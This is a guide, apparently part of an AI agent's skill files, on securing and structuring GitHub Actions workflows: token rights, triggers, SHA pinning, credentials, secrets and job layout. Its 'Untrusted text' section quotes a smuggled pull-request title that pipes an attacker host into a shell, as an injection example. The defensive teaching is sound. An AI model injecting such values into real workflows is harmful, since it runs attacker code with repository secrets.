# Workflow files

Read this before you write or review a job in a GitHub Actions
workflow file. Each section gives rules of "The four layers of a
job" in [SKILL.md](../SKILL.md), in the order of the layers, with
their reasons, examples and detail that only some changes need.
[The example workflow](../examples/workflow.yml) shows them in one
file. [Sources](sources.md) quotes the guide each rule comes from.

## Contents

- The layers in one job
- Policy: token rights, triggers, jobs skipped on a fork, time
  limits and replaced runs
- Env: pinned actions, pinned downloads, kept credentials, untrusted
  text, secrets, caches and tools
- Work
- Results
- One job that sums up the others

## The layers in one job

```yaml
  publish:
    # Policy: may it run, where, with which rights and limits.
    if: github.ref == 'refs/heads/main'
    needs: [test]
    runs-on: ubuntu-24.04
    permissions:
      contents: write
    timeout-minutes: 10
    # Env: the code, the tools and the values the work is given.
    env:
      PACKAGE_DIR: dist
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0
        with:
          persist-credentials: false
      # Work: one command.
      - id: publish
        name: publish
        env:
          REGISTRY_TOKEN: ${{ secrets.REGISTRY_TOKEN }}
        run: ci/package publish "$PACKAGE_DIR"
      # Results: what the job leaves.
      - name: keep the log
        if: ${{ !cancelled() }}
        uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1
        with:
          name: publish-log
          path: logs/publish.log
    outputs:
      url: ${{ steps.publish.outputs.url }}
```

- YAML reads a job's keys in any order, so `outputs:` can come last,
  after `steps:`. The file then reads in the order the job runs.
- A job leaves out a layer it does not need, with the layer's
  comment. Most jobs have no `if:`, no job-level `env:` and no
  `outputs:`. A job that calls a reusable workflow has no steps, so
  it has only Policy.
- The entry workflow holds the default policy: the top-level
  `permissions:` and `concurrency:`. A job repeats neither, and
  states only what differs, as `permissions:` does here.
- In a job that was already there, keep the order of its keys. Give
  the four layers to each job you add.

## Policy

### Token rights

Each run gets a token for the repository. A step that an attacker
controls can use every right the token has, so give it the fewest.

```yaml
permissions:
  contents: read

jobs:
  publish:
    permissions:
      contents: write
```

- Put the read-only block at the top of every workflow. The
  repository's default may be read-only today, and a setting someone
  can change is not a rule in the file.
- Grant a write right at the job that needs it, never for the whole
  workflow.
- Give a job that runs a pull request's code a read-only token.
  Split a workflow that builds and publishes into a build job with
  `contents: read` and a publish job that runs only on the default
  branch.

### Triggers

`pull_request` runs a pull request's code with a read-only token and
no secrets when it comes from a fork. `pull_request_target` runs
with the base repository's token and secrets. Under it, a step that
checks out or builds the pull request's code hands those to the pull
request's author.

- Use `pull_request` for checks.
- When a job needs `pull_request_target`, such as to label a pull
  request, it never checks out, builds or runs the pull request's
  code.

### Jobs skipped on a fork

A pull request from a fork gets no secrets, as "Triggers" says, and
GitHub treats one that Dependabot opens the same way. A job that
fails on an empty secret, as "Secrets" below says it must, would
fail on each of them. Skip the job there, and keep the test for
every other run:

```yaml
scan:
  if: >-
    ${{ !github.event.pull_request.head.repo.fork
    && github.event.pull_request.user.login != 'dependabot[bot]' }}
```

On a push the event has no pull request, so the job runs. An `if:`
cannot read the `secrets` context, so test for the fork and never
for the secret. The summing job below counts a skipped job as
passed.

### Time limits and replaced runs

```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.event.pull_request.number || github.run_id }}
  cancel-in-progress: true

jobs:
  check:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
```

- Set `timeout-minutes` on every job that has steps, a little above
  its slowest good run. Read that time from the recent runs. A job
  that calls a reusable workflow takes none; the jobs inside that
  workflow set theirs.
- GitHub lets one run of a group run and one wait. A new run takes
  the place of the waiting one, which is cancelled. With
  `cancel-in-progress: true` it also cancels the running one.
- The group above holds a pull request's number, so a new push
  cancels that pull request's older run.
- A run outside a pull request has no such number, so its group ends
  in its run ID and holds only that run. Each push to the default
  branch then finishes, and each commit there has a result. A group
  named for the branch alone would cancel a waiting run when a third
  push arrives.
- Start the group with `github.workflow`. Two workflow files with
  the same group name cancel each other's runs.
- Give a release workflow one fixed group, such as `release`, with
  `cancel-in-progress: false`. A release cancelled partway can leave
  a tag with no files. A second release then waits for the first.
  A third one cancels the waiting second before it starts, so start
  that one again.

## Env

### Pin actions to a commit SHA

A tag such as `v4` is a name the action's owner can move to other
code. A commit SHA cannot change. Keep the version in a comment, so a
person and an update tool can read which release it is.

```yaml
# Bad: the tag can move.
- uses: actions/checkout@v4

# Good: a full SHA, with the release it belongs to.
- uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0
```

Look the SHA up; a SHA typed from memory may name no commit, or
another one:

```sh
git ls-remote https://github.com/actions/checkout 'refs/tags/v4.4.0*'
```

When the output has a line that ends in `^{}`, use that line's SHA.
It is the commit of a tag that has its own message.

Pinned actions get no updates on their own. A
`.github/dependabot.yml` entry for the `github-actions` ecosystem
makes a pull request propose each new SHA. When the repository has
none, say so in your report, so the user can add one.

### Pin what a step downloads

A step that fetches "the latest" tool can fail, or change what it
checks, with no change in the repository.

- Download a tool by its version, and compare the file with a hash
  kept in the workflow:

  ```yaml
  - name: install the scanner
    env:
      SCANNER_VERSION: 8.21.2
      SCANNER_SHA256: <the hash the release page gives>
    run: |
      curl --fail --location --silent --show-error --output scanner.tar.gz \
        "https://example.com/scanner/v${SCANNER_VERSION}/scanner_linux_x64.tar.gz"
      sha256sum --check <<< "${SCANNER_SHA256}  scanner.tar.gz"
  ```

  The hash check reads its line from `<<<`, not from a pipe, so the
  step stays a few plain commands.

- Name a tool that a runner starts by version too, such as
  `uvx pytest@<version>`, or install from a lockfile with the command
  that reads it, such as `npm ci` or `uv sync --locked`.
- Pin a container image by digest: `image: ubuntu@sha256:<digest>`.
- Pin each language's toolchain by version, in the language's own
  file where it has one, such as `rust-toolchain.toml` or `go.mod`.
  A linter or formatter that changes with each release then cannot
  fail every pull request on the day the runner image updates.
- Name the runner image by release, such as `ubuntu-24.04`, when the
  job's result depends on what the image holds.

### Kept credentials

Checkout keeps the token in a file on the runner, where every later
step can read it. Turn that off in each job that does not push:

```yaml
- uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0
  with:
    persist-credentials: false
```

### Untrusted text

A pull request's title, text, branch name and commit messages are
written by whoever opened it. GitHub pastes a `${{ }}` expression
into the script before the shell reads it, so text inside one runs
as code.

```yaml
# Bad: a title such as `"; curl evil.example | sh; "` runs.
- run: ci/title check "${{ github.event.pull_request.title }}"

# Good: the shell reads the title as one value.
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: ci/title check "$PR_TITLE"
```

### Secrets

- Never write a secret's value into a workflow file. Read it from
  the `secrets` context.
- Pass each secret by name to the one step that needs it, through
  `env:`. Never pass the whole `secrets` context to a step or to a
  called workflow.
- Make the script that reads a secret fail when the secret is
  empty. Otherwise a job that skips its work looks like a pass. The
  test is a condition, so it goes in the script, never in a `run:`:

  ```sh
  if [[ -z "${SCAN_TERMS:-}" ]]; then
      echo "SCAN_TERMS is not set; refusing to scan nothing" >&2
      exit 1
  fi
  ```

### Caches and tools

- Cache what a job downloads or builds again on each run, such as
  dependencies. A cache is a copy that can be lost, so the job must
  pass with an empty one.
- Download a tool's release archive, as "Pin what a step downloads"
  shows, instead of building the tool from source on each run.
- A step that reads every package source of the runner can fail
  when one source it does not need is down. `apt-get update` does
  this:
  a runner image also lists the sources of other vendors' tools.
  Point it at the one file the job needs, and make it retry a failed
  download:

  ```sh
  # Bad: can fail when any source on the runner is down.
  sudo apt-get update

  # Good: reads only Ubuntu's own sources, and tries a file 3 times.
  sudo apt-get update \
    -o Dir::Etc::sourcelist=/etc/apt/sources.list.d/ubuntu.sources \
    -o Dir::Etc::sourceparts=- \
    -o Acquire::Retries=3
  ```

  The file name is the one on `ubuntu-24.04`. An older image keeps
  Ubuntu's sources in `/etc/apt/sources.list`.

## Work

The work layer is one step that runs one command. "Scripts hold the
logic" in [SKILL.md](../SKILL.md) and [CI scripts](ci-scripts.md)
say what that command is.

```yaml
# Bad: three checks typed into the workflow. None runs on a PC with
# one command, and the next check becomes a fourth step.
- run: uv run ruff check .
- run: uv run ruff format --check .
- run: uv run pytest

# Good: one command, which a person runs the same way.
- name: check
  run: make check
```

- Jobs run side by side unless one `needs` another. Where the tests
  take minutes, give format and lint a job of their own, so that
  their result arrives in the first minute. That job still runs one
  command, such as `make lint`. Every other new check joins the
  command of the job it belongs in, as Work in
  [SKILL.md](../SKILL.md) says.

## Results

A job's result is the exit code of its work step. The results layer
holds only what the job leaves beside that code:

- Logs, uploaded as an artifact. Give the step
  `if: ${{ !cancelled() }}`, so that it also runs when the work
  step failed. A plain step is skipped then, and the failed run
  would keep no log.
- A file that only a later job reads, such as a built package,
  uploaded as an artifact. Give that step no `if:`, since a failed
  build has no file to pass on.
- Values for later jobs, declared in `outputs:`.
  [Parts, names and values](parts-and-values.md) shows a job that
  reads one.

```yaml
# Bad: the test step cannot fail the job, so a failed run is green.
- run: make check
  continue-on-error: true
- uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1

# Good: the job fails with its command, and the upload still runs.
- run: make check
- if: ${{ !cancelled() }}
  uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1
```

Both uploads leave out their `with:` block, to keep the example
short. An artifact's name is used by each job that downloads it, so
find those jobs before you change it, as
[parts, names and values](parts-and-values.md) says.

## One job that sums up the others

Add this job only when a branch requires checks, or when the user
asks for a required check. Branch protection names required checks
by job name, and this job is then the only name it needs:

```yaml
  ci-ok:
    # Policy
    if: always()
    needs: [lint, test]
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    steps:
      # Work
      - name: fail when a needed job failed or was cancelled
        if: >-
          ${{ contains(needs.*.result, 'failure')
          || contains(needs.*.result, 'cancelled') }}
        run: exit 1
```

- `if: always()` on the job makes it run when a needed job failed.
  Without it the job is skipped, and GitHub counts a skipped
  required check as passed.
- The step runs only when a needed job ended as `failure` or
  `cancelled`, and then fails the job. A needed job that ended as
  `success` or `skipped` leaves the step skipped, so the job passes.
- The job has no Env layer, since it reads no code. It needs no
  script either: its one condition is an expression, and its
  command is one word.
- List every other job in `needs`. A job left out does not gate the
  merge.
- Make the job required only when the user asks, as "Names others
  depend on" in [SKILL.md](../SKILL.md) says.
- A repository that requires no check gets no such job. Each job's
  own result already shows on the pull request, and nothing would
  read the sum.
